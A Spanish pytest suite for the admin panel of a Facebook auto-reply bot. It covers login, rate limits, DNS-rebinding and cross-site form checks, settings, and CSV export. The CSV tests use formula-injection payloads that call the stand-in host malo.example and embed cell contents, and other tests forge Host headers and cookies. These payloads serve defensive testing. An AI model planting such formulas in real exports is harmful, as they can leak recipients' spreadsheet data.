from datetime import timedelta

import pytest
from fastapi.testclient import TestClient

from bot import config
from bot.ritmo import iso
from conftest import AHORA, PAGINA, meter_comentario
from panel.app import crear_app

CONTRASENA = "clave-panel"


@pytest.fixture
def cliente(conn, tmp_path):
    datos = config.carpeta_datos()
    (datos / ".env").write_text(f"PANEL_CONTRASENA={CONTRASENA}\n", encoding="utf-8")
    meter_comentario(conn, "c1", "ana", texto="info")
    meter_comentario(conn, "c2", "luis", estado="fallido")
    with conn:
        conn.execute("INSERT INTO textos (tipo, contenido) VALUES ('dm', 'Hola {nombre}, mira {landing}')")
        conn.execute("INSERT INTO acciones (tipo, resultado, hecho_en) VALUES ('dm', 'ok', ?)", (iso(AHORA),))
    c = TestClient(crear_app(), base_url="http://127.0.0.1")
    r = c.post("/entrar", data={"contrasena": CONTRASENA}, follow_redirects=False)
    assert r.status_code == 303
    return c


def test_sin_entrar_redirige_al_login(conn):
    (config.carpeta_datos() / ".env").write_text(f"PANEL_CONTRASENA={CONTRASENA}\n", encoding="utf-8")
    c = TestClient(crear_app(), base_url="http://127.0.0.1")
    r = c.get("/", follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/entrar"
    r = c.post("/entrar", data={"contrasena": "mala"}, follow_redirects=False)
    assert r.status_code == 401


def test_sin_contrasena_no_deja_ver_nada_y_pide_crearla(conn):
    c = TestClient(crear_app(), base_url="http://127.0.0.1")
    r = c.get("/", follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/entrar"
    assert "Crear contraseña" in c.get("/entrar").text
    assert c.post("/entrar", data={"contrasena": ""}).status_code in (401, 422)


def test_contrasena_con_enie_o_tildes_deja_volver_a_entrar(conn):
    """Auditoría 26 nov: «contraseña» se podía crear, pero al volver a entrar daba error 500 y el cliente se
    quedaba fuera del panel (la comparación no aceptaba ñ ni tildes)."""
    c = TestClient(crear_app(), base_url="http://127.0.0.1")
    r = c.post("/entrar/crear", data={"nueva": "contraseñaÁé", "repetida": "contraseñaÁé"}, follow_redirects=False)
    assert r.status_code == 303
    otro = TestClient(crear_app(), base_url="http://127.0.0.1")  # otro navegador (o la cookie borrada): hay que escribirla
    assert otro.post("/entrar", data={"contrasena": "contrasenaAe"}, follow_redirects=False).status_code == 401
    assert otro.post("/entrar", data={"contrasena": "contraseñaÁé"}, follow_redirects=False).status_code == 303
    assert otro.get("/", follow_redirects=False).status_code == 200


def test_cookie_rara_no_da_error_y_pide_entrar(conn):
    (config.carpeta_datos() / ".env").write_text(f"PANEL_CONTRASENA={CONTRASENA}\n", encoding="utf-8")
    c = TestClient(crear_app(), base_url="http://127.0.0.1")
    r = c.get("/", headers={"Cookie": "panel_bot_fb=ñandú".encode()}, follow_redirects=False)  # bytes, como un navegador
    assert r.status_code == 303 and r.headers["location"] == "/entrar"


@pytest.mark.parametrize("host", ["web-mala.example", "rebind.web-mala.example:8766", "192.168.1.20:8766"])
def test_dns_rebinding_otra_direccion_no_entra(cliente, host):
    """Auditoría 26 nov (hallazgo 10): una web maliciosa que hace que su dominio apunte a 127.0.0.1 llega al panel
    con su propio nombre en «Host». Solo se atiende a 127.0.0.1 / localhost, ni siquiera con la sesión puesta."""
    assert cliente.get("/", headers={"Host": host}).status_code == 400
    assert cliente.post("/entrar", data={"contrasena": CONTRASENA}, headers={"Host": host}).status_code == 400


@pytest.mark.parametrize("host", ["127.0.0.1:8766", "localhost:8766", "[::1]:8766", "127.0.0.1"])
def test_direcciones_locales_si_entran(cliente, host):
    assert cliente.get("/", headers={"Host": host}).status_code == 200


@pytest.mark.parametrize("origen", ["https://web-mala.example", "http://127.0.0.1:8791", "null"])
def test_formulario_enviado_desde_otra_web_se_rechaza(cliente, conn, origen):
    """Otra web (o el panel de prueba de otro puerto, que para el navegador es «el mismo sitio») no puede pulsar
    botones del panel aunque el navegador lleve la sesión: se mira el origen del formulario."""
    r = cliente.post("/apagar", headers={"Origin": origen}, follow_redirects=False)
    assert r.status_code == 403
    r = cliente.post("/apagar", headers={"Referer": origen + "/ajustes"} if origen != "null" else {"Origin": "null"},
                     follow_redirects=False)
    assert r.status_code == 403


def test_formulario_del_propio_panel_si_funciona(cliente):
    r = cliente.post("/entrar", data={"contrasena": CONTRASENA}, headers={"Origin": "http://127.0.0.1"},
                     follow_redirects=False)
    assert r.status_code == 303


def test_otra_web_no_puede_crear_la_contrasena_la_primera_vez(conn):
    """Hallazgo 13: entre la instalación y el momento en que el cliente crea su contraseña, otra web abierta no
    puede adelantarse y crearla ella."""
    c = TestClient(crear_app(), base_url="http://127.0.0.1")
    r = c.post("/entrar/crear", data={"nueva": "atacante1", "repetida": "atacante1"},
               headers={"Origin": "https://web-mala.example"}, follow_redirects=False)
    assert r.status_code == 403
    assert not config.cargar_secretos().get("PANEL_CONTRASENA")


def test_muchas_contrasenas_falsas_seguidas_hacen_esperar(conn, monkeypatch):
    """Hallazgo 10: sin límite se podían probar contraseñas sin parar. Tras 5 fallos seguidos hay que esperar (cada
    vez más); mientras, ni la buena entra. Pasada la espera, la buena entra y el contador vuelve a cero."""
    from panel import app as panel_app

    reloj = [1000.0]
    monkeypatch.setattr(panel_app, "_reloj", lambda: reloj[0])
    (config.carpeta_datos() / ".env").write_text(f"PANEL_CONTRASENA={CONTRASENA}\n", encoding="utf-8")
    c = TestClient(crear_app(), base_url="http://127.0.0.1")
    for _ in range(5):
        assert c.post("/entrar", data={"contrasena": "mala"}).status_code == 401
    r = c.post("/entrar", data={"contrasena": CONTRASENA}, follow_redirects=False)
    assert r.status_code == 429 and "Espera" in r.text
    reloj[0] += 61
    assert c.post("/entrar", data={"contrasena": CONTRASENA}, follow_redirects=False).status_code == 303
    assert c.post("/entrar", data={"contrasena": "mala"}).status_code == 401  # contador a cero: avisa normal


@pytest.mark.parametrize("ruta", ["/", "/textos", "/ajustes", "/correo", "/registro", "/registro.csv", "/conexion",
                                  "/publicaciones", "/leads", "/leads.csv", "/usuarios", "/admin", "/admin?ver=meta"])
def test_cada_pagina_responde_200(cliente, ruta):
    assert cliente.get(ruta).status_code == 200


def test_rutas_de_tiktok_ya_no_existen(cliente):
    for ruta in ("/reels", "/cuenta"):
        assert cliente.get(ruta).status_code == 404, ruta
    for ruta in ("/velocidad", "/quitar-freno", "/cuenta/conectar", "/registro/privado/x", "/registro/publica/x"):
        assert cliente.post(ruta).status_code in (404, 405), ruta


def test_cabecera_del_panel_de_facebook(cliente):
    html = cliente.get("/").text
    assert "Panel del bot de Facebook" in html and "TikTok" not in html
    assert 'href="/conexion"' in html and 'href="/publicaciones"' in html and 'href="/reels"' not in html


def test_inicio_muestra_estado_cola_y_modo_prueba(cliente):
    html = cliente.get("/").text
    assert "Modo de prueba" in html
    assert "persona esperando su mensaje" in html and ">1<" in html  # 1 comentario en cola


def test_inicio_lleva_a_la_lista_de_quien_espera_su_mensaje(cliente, conn):
    """Pulsar el número (o «Ver quiénes son») abre la lista de quienes aún no han recibido su mensaje.
    Cuenta también a quien espera un reintento: tampoco le ha llegado nada."""
    meter_comentario(conn, "c3", "marta", estado="reintentar")
    html = cliente.get("/").text
    assert 'href="/registro?estado=pendientes"' in html and "Ver quiénes son" in html
    assert ">2<" in html  # ana (en cola) + marta (reintento)


def test_inicio_sin_nadie_esperando_no_ofrece_la_lista(cliente, conn):
    with conn:
        conn.execute("UPDATE comentarios SET estado = 'completado' WHERE estado = 'pendiente'")
    assert "Ver quiénes son" not in cliente.get("/").text


def test_registro_pendientes_solo_quien_aun_no_tiene_su_mensaje(cliente, conn):
    meter_comentario(conn, "c3", "marta", estado="reintentar")
    meter_comentario(conn, "c4", "pepe", estado="completado", post=f"{PAGINA}_2")
    html = cliente.get("/registro?estado=pendientes").text
    assert "ana" in html and "marta" in html
    assert "luis" not in html and "pepe" not in html
    assert "aún no han recibido su mensaje" in html


def test_pausar_y_reanudar(cliente, conn):
    cliente.post("/pausar")
    assert config.leer(conn, "orden_pausa") is True
    cliente.post("/reanudar")
    assert config.leer(conn, "orden_pausa") is False


@pytest.mark.parametrize("modo", ["parado_revision", "token_invalido"])
def test_reanudar_saca_de_las_paradas_que_necesitan_a_una_persona(cliente, conn, modo):
    with conn:
        conn.execute("UPDATE estado_bot SET modo = ?", (modo,))
    assert "Reanudar" in cliente.get("/").text
    cliente.post("/reanudar")
    assert conn.execute("SELECT modo FROM estado_bot").fetchone()[0] == "activo"
    assert conn.execute("SELECT COUNT(*) FROM eventos WHERE tipo = 'reanudar'").fetchone()[0] == 1


def test_reanudar_no_corta_la_espera_por_el_limite_de_meta(cliente, conn):
    with conn:
        conn.execute("UPDATE estado_bot SET modo = 'limite_meta', frenado_hasta = '2099-01-01T00:00:00+00:00'")
    assert "En espera por Meta" in cliente.get("/").text
    cliente.post("/reanudar")
    assert conn.execute("SELECT modo FROM estado_bot").fetchone()[0] == "limite_meta"


def test_token_invalido_pide_reconectar_la_pagina(cliente, conn):
    with conn:
        conn.execute("UPDATE estado_bot SET modo = 'token_invalido'")
    html = cliente.get("/").text
    assert "Hay que reconectar la Página" in html and 'href="/conexion"' in html


def test_textos_crear_editar_desactivar_y_aviso_sin_landing(cliente, conn):
    cliente.post("/textos/nuevo", data={"tipo": "dm", "contenido": "Hola {nombre} sin enlace"})
    fila = conn.execute("SELECT * FROM textos WHERE contenido LIKE '%sin enlace'").fetchone()
    assert fila["activo"] == 1
    html = cliente.get("/textos").text
    assert "no lleva {landing}" in html
    assert "Hola María sin enlace" in html  # vista previa
    cliente.post(f"/textos/{fila['id']}", data={"contenido": "Hola {nombre}, mira {landing}", "activo": "0"})
    fila = conn.execute("SELECT * FROM textos WHERE id = ?", (fila["id"],)).fetchone()
    assert fila["activo"] == 0 and "{landing}" in fila["contenido"]


def test_textos_publicos_ya_no_filtran_telefonos(cliente, conn):
    """Plan 2.0 (P5, R7): sin el filtro «sin teléfono en público». Los textos los escribe el equipo."""
    r = cliente.post("/textos/nuevo", data={"tipo": "respuesta", "contenido": "Llama al 801 555 1234"},
                     follow_redirects=False)
    assert "error=numero" not in r.headers["location"]
    assert conn.execute("SELECT COUNT(*) FROM textos WHERE tipo = 'respuesta'").fetchone()[0] == 1


def test_textos_de_tiktok_no_se_pueden_crear(cliente, conn):
    cliente.post("/textos/nuevo", data={"tipo": "bienvenida", "contenido": "Hola"})
    assert conn.execute("SELECT COUNT(*) FROM textos WHERE tipo = 'bienvenida'").fetchone()[0] == 0


def test_ajustes_se_guardan_y_validan(cliente, conn):
    r = cliente.post("/ajustes", data={
        "landing": "https://academia.com", "tope_diario_dm": "150", "emails_alerta": "a@b.com", "modo_prueba": "1",
        "usuarios_prueba": "Ana López\n12345", "me_gusta": "1",
    })
    assert r.status_code == 200
    assert config.leer(conn, "tope_diario_dm") == 150
    assert config.leer(conn, "usuarios_prueba") == ["Ana López", "12345"]
    assert config.leer(conn, "me_gusta") is True
    assert config.leer(conn, "responder_respuestas") is False  # casilla desmarcada = no
    r = cliente.post("/ajustes", data={"tope_diario_dm": "muchos"})
    assert r.status_code == 400
    assert config.leer(conn, "tope_diario_dm") == 150


def test_registro_filtra_y_exporta_csv(cliente):
    html = cliente.get("/registro?estado=fallido").text
    assert "luis" in html and "ana" not in html
    csv = cliente.get("/registro.csv").text
    assert csv.startswith("\ufeff")  # BOM: Excel abre bien tildes y emojis
    csv = csv.lstrip("\ufeff")
    assert csv.splitlines()[0].startswith('"id",')
    assert "ana" in csv and "luis" in csv


def test_excel_descargado_no_ejecuta_formulas(cliente, conn):
    """Auditoría 26 nov (hallazgo 12): un comentario o nombre que empiece por = + - @ se abría en Excel como fórmula
    (p. ej. un enlace trampa en el Excel con los teléfonos de los leads). Se le pone ' delante. Los teléfonos
    (+1 801…) se dejan como están."""
    import csv as csvmod
    import io

    malo = '=HYPERLINK("http://malo.example/?x="&A1,"Pulsa")'
    with conn:
        conn.execute("UPDATE comentarios SET texto = ? WHERE id = 'c1'", (malo,))
        conn.execute("INSERT INTO leads (user_id, usuario, nombre, telefono, creado_en) VALUES "
                     "('psid-ana', '=1+1', '=1+1', '+18015551234', '2026-11-24T18:00:00+00:00')")

    def filas(ruta):
        return list(csvmod.reader(io.StringIO(cliente.get(ruta).text.lstrip("\ufeff"))))

    registro = filas("/registro.csv")
    texto = registro[0].index("texto")
    assert any(f[texto] == "'" + malo for f in registro[1:])
    leads_csv = filas("/leads.csv")
    cab, fila = leads_csv[0], leads_csv[1]
    assert fila[cab.index("nombre_facebook")] == "'=1+1"
    assert fila[cab.index("telefono")] == "+18015551234"
    assert fila[cab.index("id_facebook")] == "psid-ana"


def test_excel_en_espanol_no_ejecuta_formulas_despues_de_un_punto_y_coma(cliente, conn):
    """Auditoría 29 nov (#31): en un Excel en español (es-ES, es-MX) el separador es «;». Un nombre como
    «Ana;=HYPERLINK(…)» partía la celda en dos y la segunda era una fórmula. Ahora todas las celdas van entre
    comillas y lo que va después de cada «;», tabulador o salto de línea también lleva ' delante."""
    import csv as csvmod
    import io

    from panel.app import _celda

    assert _celda("Ana;=1+1") == "Ana;'=1+1"
    assert _celda("Hola\n@SUM(A1)\tx\t-2+3") == "Hola\n'@SUM(A1)\tx\t'-2+3"
    assert _celda("Ana;+1 801 555 1234;@ana.tk") == "Ana;+1 801 555 1234;@ana.tk"  # teléfono y @usuario: como están
    malo = 'Ana;=HYPERLINK("http://malo.example/?t="&D2;"Ver")'
    with conn:
        conn.execute("UPDATE comentarios SET texto = ?, nombre = ? WHERE id = 'c1'", (malo, malo))
        conn.execute("INSERT INTO leads (user_id, usuario, nombre, telefono, creado_en) VALUES "
                     "('psid-ana', ?, ?, '+18015551234', '2026-11-24T18:00:00+00:00')", (malo, malo))
    cliente.post("/pausar")  # algo en Administración
    for ruta in ("/leads.csv", "/registro.csv", "/admin/linea.csv"):
        texto = cliente.get(ruta).text.lstrip("﻿")
        assert all(linea.startswith('"') for linea in texto.splitlines()), ruta  # cada celda entre comillas
        for fila in csvmod.reader(io.StringIO(texto), delimiter=";"):  # como lo trocea un Excel en español
            assert not any(celda.strip().startswith(("=", "+", "-", "@")) for celda in fila), (ruta, fila)
    leads_csv = list(csvmod.reader(io.StringIO(cliente.get("/leads.csv").text.lstrip("﻿"))))
    assert leads_csv[1][leads_csv[0].index("nombre_facebook")] == """Ana;'=HYPERLINK("http://malo.example/?t="&D2;"Ver")"""


@pytest.mark.parametrize("campo,valor", [("tope_diario_dm", "1000000"), ("tope_diario_dm", "-3")])
def test_ajustes_con_numeros_absurdos_no_se_guardan(cliente, conn, campo, valor):
    """Hallazgo 14: un número absurdo se guardaba sin queja. Ahora se avisa en la propia página y no se guarda nada."""
    antes = config.leer(conn, campo)
    r = cliente.post("/ajustes", data={"landing": "https://academia.com", campo: valor})
    assert r.status_code == 400 and "entre" in r.text
    assert config.leer(conn, campo) == antes


@pytest.mark.parametrize("clave,valor", [("tope_diario_dm", 1_000_000), ("tope_diario_dm", -1), ("cola_alerta", 0)])
def test_config_rechaza_numeros_fuera_de_rango(clave, valor):
    """La misma red de seguridad para config.toml (lo que no pasa por el panel)."""
    with pytest.raises(config.ErrorConfig):
        config.validar(clave, valor)


def test_sin_senal_del_bot_en_10_min_avisa_que_no_responde(cliente, conn):
    from datetime import UTC, datetime
    ahora = datetime.now(UTC)
    with conn:
        conn.execute("UPDATE estado_bot SET modo = 'activo', ultimo_latido = ? WHERE id = 1", (iso(ahora - timedelta(minutes=30)),))
    html = cliente.get("/").text
    assert "El bot no responde" in html and "Trabajando" not in html
    assert "El bot no responde" in cliente.get("/textos").text  # también en la cabecera de las demás páginas
    with conn:
        conn.execute("UPDATE estado_bot SET ultimo_latido = ? WHERE id = 1", (iso(ahora - timedelta(minutes=2)),))
    html = cliente.get("/").text
    # sin la Página ni el correo no dice «Trabajando» sino que le falta configurar (fase 3)
    assert "El bot no responde" not in html and "Le falta algo para trabajar" in html


def test_tras_reanudar_no_dice_en_pausa_aunque_el_bot_aun_no_haya_dado_la_vuelta(cliente, conn):
    from datetime import UTC, datetime
    with conn:  # el bot apuntó «pausado» y aún no ha leído la orden de reanudar
        conn.execute("UPDATE estado_bot SET modo = 'pausado', ultimo_latido = ? WHERE id = 1", (iso(datetime.now(UTC)),))
    cliente.post("/reanudar")
    html = cliente.get("/").text
    # Hasta que el bot da la vuelta no se sabe si de verdad trabaja (p. ej. puede faltar la cuenta): «Reanudando…»
    assert "En pausa" not in html and "Reanudando" in html and "Trabajando" not in html and 'action="/pausar"' in html


def test_correo_sin_js_solo_envia_la_clave_del_proveedor_elegido(cliente):
    html = cliente.get("/correo").text
    gmail = html.split('id="clave"')[0].rsplit("<input", 1)[1] + html.split('id="clave"')[1].split(">", 1)[0]
    otro = html.split('id="clave-otro"')[0].rsplit("<input", 1)[1] + html.split('id="clave-otro"')[1].split(">", 1)[0]
    assert "disabled" not in gmail and "disabled" in otro  # por defecto, Gmail


def test_inicio_lista_los_primeros_pasos_que_faltan(cliente, conn):
    config.guardar(conn, "landing", "")
    html = cliente.get("/").text
    assert "Antes de que el bot pueda trabajar" in html
    assert "Conecta la Página de Facebook" in html and 'href="/conexion"' in html
    assert "Falta configurar el correo de alertas" in html
    assert "Escribe el enlace de tu página (landing)" in html
    assert 'href="/textos#grupo-respuesta"' in html and "grupo-respuesta_alt" not in html
    assert "Todo en orden" not in html  # no dice «todo en orden» si le falta configuración
    assert "de 5 pasos necesarios hechos" in html
    config.guardar(conn, "landing", "https://academia.com/clase")
    config.guardar_secretos({"META_PAGE_ID": "123", "META_PAGE_TOKEN": "tok"})
    with conn:
        conn.execute("INSERT INTO textos (tipo, contenido) VALUES ('respuesta', 'Te escribo por privado')")
    html = cliente.get("/").text
    assert "Escribe el enlace de tu página (landing)" not in html and 'href="/textos#grupo-respuesta"' not in html
    assert "Conecta la Página de Facebook" not in html


def test_ajustes_con_error_conserva_lo_escrito(cliente, conn):
    r = cliente.post("/ajustes", data={"landing": "https://nueva.com/x", "tope_diario_dm": "abc"})
    assert r.status_code == 400 and "No se ha guardado" in r.text
    assert 'value="https://nueva.com/x"' in r.text and 'value="abc"' in r.text
    assert config.leer(conn, "landing") != "https://nueva.com/x"  # no se guardó nada


def test_textos_recomienda_3_versiones(cliente):
    assert "3 o más versiones" in cliente.get("/textos").text  # el cliente de prueba tiene 1 sola versión del mensaje


def test_apagar_y_encender_el_bot(cliente, conn):
    """El cliente apaga el bot del todo y sigue apagado al reiniciar."""
    assert "Apagar el bot" in cliente.get("/").text
    cliente.post("/apagar")
    assert config.leer(conn, "apagado") is True
    assert conn.execute("SELECT modo FROM estado_bot").fetchone()[0] == "apagado"
    pagina = cliente.get("/").text
    assert "Apagado" in pagina and "Encender" in pagina and 'action="/pausar"' not in pagina
    cliente.post("/encender")
    assert config.leer(conn, "apagado") is False
    assert "Apagar el bot" in cliente.get("/").text


def test_apagar_y_encender_no_quitan_una_parada(cliente, conn):
    with conn:
        conn.execute("UPDATE estado_bot SET modo = 'token_invalido'")
    cliente.post("/apagar")
    cliente.post("/encender")
    assert conn.execute("SELECT modo FROM estado_bot").fetchone()[0] == "token_invalido"


def test_apagado_sin_latido_no_dice_que_no_responde(cliente, conn):
    config.guardar(conn, "apagado", True)
    with conn:
        conn.execute("UPDATE estado_bot SET modo = 'apagado', ultimo_latido = ?", (iso(AHORA - timedelta(hours=5)),))
    pagina = cliente.get("/").text
    assert "Apagado" in pagina and "no responde" not in pagina


def test_textos_avisa_en_rojo_de_los_que_hacen_falta(cliente, conn):
    with conn:
        conn.execute("DELETE FROM textos")
    html = cliente.get("/textos").text
    # vacíos: mensaje privado y respuesta (necesarios) en rojo; confirmar número, en ámbar (Plan 2.0, R6)
    assert html.count("el bot no podrá usar este tipo de texto") == 2
    assert "el bot no mandará este mensaje" in html


def test_ajustes_cambiar_el_modo_de_prueba_queda_apuntado(cliente, conn):
    config.guardar(conn, "modo_prueba", True)
    cliente.post("/ajustes", data={"landing": "https://academia.com", "modo_prueba": "1"})
    assert conn.execute("SELECT COUNT(*) FROM eventos WHERE tipo = 'modo_prueba'").fetchone()[0] == 0
    r = cliente.post("/ajustes", data={"landing": "https://academia.com"})  # casilla sin marcar = modo real
    assert r.status_code == 200 and config.leer(conn, "modo_prueba") is False
    assert conn.execute("SELECT detalle FROM eventos WHERE tipo = 'modo_prueba'").fetchone()[0] == "modo de prueba quitado"


def test_conexion_y_publicaciones_esqueleto(cliente, conn):
    assert "Conecta tu Página en 3 pasos" in cliente.get("/conexion").text  # sin Página: los pasos para conectarla
    config.guardar_secretos({"META_PAGE_ID": "111222333", "META_PAGE_TOKEN": "EAAGsecretodelapagina9876"})
    with conn:
        conn.execute("INSERT INTO avisos_meta (recibido_en, campo, resumen, firma_ok) VALUES (?, 'feed', 'comentario', 1)",
                     (iso(AHORA),))
    html = cliente.get("/conexion").text
    assert "Conectada" in html and "111222333" in html and "comentario" in html
    assert "EAAGsecreto" not in html and "…9876" in html  # del token solo los 4 últimos
    html = cliente.get("/publicaciones").text
    assert "Publicación …" in html and "<strong>2</strong>" in html


# ---------------------------------------------------------------- auditoría 26 nov, hallazgo 19


def test_la_contrasena_del_panel_no_queda_legible_en_el_archivo_de_claves(conn):
    """Antes se guardaba tal cual en .env. Una instalación anterior (contraseña en claro) se convierte sola al
    arrancar el panel y la misma contraseña sigue sirviendo."""
    env = config.carpeta_datos() / ".env"
    env.write_text(f"PANEL_CONTRASENA={CONTRASENA}\n", encoding="utf-8")
    c = TestClient(crear_app(), base_url="http://127.0.0.1")
    assert CONTRASENA not in env.read_text(encoding="utf-8")
    assert config.es_resumen(config.cargar_secretos().get("PANEL_CONTRASENA"))
    assert c.post("/entrar", data={"contrasena": CONTRASENA}, follow_redirects=False).status_code == 303
    assert c.get("/", follow_redirects=False).status_code == 200
    # Con el panel ya en marcha, alguien la escribe a mano en el .env (p. ej. soporte, para dar una nueva): vale y
    # se convierte en cuanto se usa.
    config.guardar_secretos({"PANEL_CONTRASENA": "otra-clave-9"})
    otro = TestClient(crear_app(), base_url="http://127.0.0.1")
    assert otro.post("/entrar", data={"contrasena": "otra-clave-9"}, follow_redirects=False).status_code == 303
    assert "otra-clave-9" not in env.read_text(encoding="utf-8")


def test_la_sesion_caduca_a_los_30_dias(conn, monkeypatch):
    import panel.app as panel_app

    (config.carpeta_datos() / ".env").write_text(f"PANEL_CONTRASENA={CONTRASENA}\n", encoding="utf-8")
    monkeypatch.setattr(panel_app, "ahora", lambda: AHORA)
    c = TestClient(crear_app(), base_url="http://127.0.0.1")
    c.post("/entrar", data={"contrasena": CONTRASENA})
    monkeypatch.setattr(panel_app, "ahora", lambda: AHORA + timedelta(days=29))
    assert c.get("/", follow_redirects=False).status_code == 200
    monkeypatch.setattr(panel_app, "ahora", lambda: AHORA + timedelta(days=30, minutes=1))
    r = c.get("/", follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/entrar"


def test_la_cookie_no_se_puede_alargar_ni_copiar_de_la_version_anterior(cliente):
    import hashlib
    import hmac

    valor = cliente.cookies.get("panel_bot_fb")
    expira, _, firma = valor.partition(".")
    cliente.cookies.set("panel_bot_fb", f"{int(expira) + 365 * 86400}.{firma}")  # «caduca dentro de un año»
    assert cliente.get("/", follow_redirects=False).status_code == 303
    # La cookie de antes (siempre la misma, sacada de la contraseña) ya no vale.
    vieja = hmac.new(CONTRASENA.encode(), b"panel-bot-tiktok", hashlib.sha256).hexdigest()
    cliente.cookies.set("panel_bot_fb", vieja)
    assert cliente.get("/", follow_redirects=False).status_code == 303


def test_salir_solo_cierra_la_sesion_de_este_navegador(cliente):
    """Auditoría 29 nov (#19): «Salir» cambiaba la clave de las sesiones (PANEL_SESION, una para todos) y echaba
    del panel a todos los usuarios. Ahora solo borra la cookie de quien sale. Cerrar todas: en Usuarios (dueño)."""
    otro = TestClient(crear_app(), base_url="http://127.0.0.1")  # p. ej. el panel abierto en otro navegador
    otro.post("/entrar", data={"contrasena": CONTRASENA})
    assert otro.get("/", follow_redirects=False).status_code == 200
    clave_antes = config.cargar_secretos().get("PANEL_SESION")
    assert 'action="/salir"' in cliente.get("/ajustes").text
    r = cliente.post("/salir", follow_redirects=False)
    assert r.status_code == 303 and r.headers["location"] == "/entrar"
    assert cliente.get("/", follow_redirects=False).status_code == 303
    assert otro.get("/", follow_redirects=False).status_code == 200  # el otro navegador sigue dentro
    assert config.cargar_secretos().get("PANEL_SESION") == clave_antes
    # La contraseña sigue siendo la misma.
    assert cliente.post("/entrar", data={"contrasena": CONTRASENA}, follow_redirects=False).status_code == 303
    assert cliente.get("/", follow_redirects=False).status_code == 200


def test_salir_desde_otra_web_no_hace_nada(cliente):
    r = cliente.post("/salir", headers={"origin": "http://otra-web.com"}, follow_redirects=False)
    assert r.status_code == 403
    assert cliente.get("/", follow_redirects=False).status_code == 200


def test_inicio_avisa_si_no_salen_los_correos_de_aviso_hasta_que_vuelven_a_salir(cliente, conn):
    from datetime import UTC, datetime
    ahora_real = datetime.now(UTC)
    assert "No te están llegando los correos" not in cliente.get("/").text
    with conn:
        conn.execute("INSERT INTO eventos (tipo, detalle, creado_en) VALUES ('alerta_fallida', ?, ?)",
                     ("email no enviado (🟡 Bot de Facebook · En espera: vuelve solo): El correo o la contraseña no son correctos.",
                      iso(ahora_real - timedelta(minutes=5))))
    texto = cliente.get("/").text
    assert "No te están llegando los correos" in texto and "El correo o la contraseña no son correctos." in texto
    with conn:  # vuelve a salir un aviso: el panel deja de avisar
        conn.execute("INSERT INTO eventos (tipo, detalle, creado_en) VALUES ('alerta_email', 'x', ?)", (iso(ahora_real),))
    assert "No te están llegando los correos" not in cliente.get("/").text


def _reciente(conn):
    """Las pruebas usan AHORA (24 nov); «Necesitan atención» mira los últimos 7 días de verdad."""
    from datetime import UTC, datetime

    with conn:
        conn.execute("UPDATE comentarios SET recibido_en = ?", (iso(datetime.now(UTC) - timedelta(minutes=10)),))


def test_necesitan_atencion_reune_a_quien_el_bot_no_pudo_terminar(cliente, conn):
    meter_comentario(conn, "c9", "linda", estado="fallido")  # Plan 2.0: sin completado_alt
    meter_comentario(conn, "c10", "bien", estado="completado")
    _reciente(conn)
    texto = cliente.get("/registro?estado=atender").text
    assert "Necesitan atención" in texto
    assert "linda" in texto and ">bien<" not in texto
    assert "luis" in texto  # fallido: el bot no pudo terminar
    inicio = cliente.get("/").text
    assert 'href="/registro?estado=atender"' in inicio


def test_necesitan_atencion_muestra_a_cada_persona_una_sola_vez_con_su_ultimo_comentario(cliente, conn):
    meter_comentario(conn, "viejo", "linda", texto="comentario viejo", estado="fallido", hace_min=300)
    meter_comentario(conn, "nuevo", "linda", texto="comentario nuevo", estado="fallido", hace_min=5,
                     post=f"{PAGINA}_2")
    with conn:
        conn.execute("UPDATE comentarios SET recibido_en = comentado_en")
    from datetime import UTC, datetime
    with conn:
        conn.execute("UPDATE comentarios SET recibido_en = ? WHERE id = 'viejo'", (iso(datetime.now(UTC) - timedelta(hours=5)),))
        conn.execute("UPDATE comentarios SET recibido_en = ? WHERE id != 'viejo'", (iso(datetime.now(UTC) - timedelta(minutes=5)),))
    texto = cliente.get("/registro?estado=atender").text
    assert texto.count("<strong>linda</strong>") == 1
    assert "comentario nuevo" in texto and "comentario viejo" not in texto
    assert cliente.get("/registro").text.count("comentario viejo") == 1  # el Registro completo sigue con todos


def test_textos_no_deja_guardar_sin_respuesta(cliente, conn):
    """Plan 2.0 (R6): no se puede dejar sin ningún texto activo el mensaje privado ni la respuesta pública."""
    with conn:
        conn.execute("UPDATE textos SET activo = 0 WHERE tipo = 'respuesta'")
        conn.execute("INSERT INTO textos (tipo, contenido) VALUES ('respuesta', 'Te escribo por privado')")
    tid = conn.execute("SELECT id FROM textos WHERE tipo = 'respuesta' AND activo = 1").fetchone()[0]
    r = cliente.post(f"/textos/{tid}", data={"contenido": "Te escribo por privado", "activo": "0"},
                     follow_redirects=False)
    assert "error=ultimo" in r.headers["location"]
    assert conn.execute("SELECT activo FROM textos WHERE id = ?", (tid,)).fetchone()[0] == 1
    assert "al menos una versión activa" in cliente.get("/textos?error=ultimo").text
    dm = conn.execute("SELECT id FROM textos WHERE tipo = 'dm' AND activo = 1").fetchall()
    assert len(dm) == 1
    r = cliente.post(f"/textos/{dm[0][0]}", data={"contenido": "Hola {nombre}, mira {landing}", "activo": "0"},
                     follow_redirects=False)
    assert "error=ultimo" in r.headers["location"]


def test_registro_ensena_la_mencion(cliente, conn):
    """contracts/panel.md: el Registro dice si la respuesta pública fue una @mención."""
    with conn:
        conn.execute("UPDATE comentarios SET estado = 'completado' WHERE id = 'c1'")
        conn.execute("INSERT INTO trabajos_perfil (tipo, datos, comentario_id, estado, creado_en, resultado) "
                     "VALUES ('responder', '{}', 'c1', 'hecho', ?, ?)",
                     (iso(AHORA), '{"ok": true, "respuesta_id": "9", "via": "mencion", "existe": true}'))
    assert "con @mención" in cliente.get("/registro").text
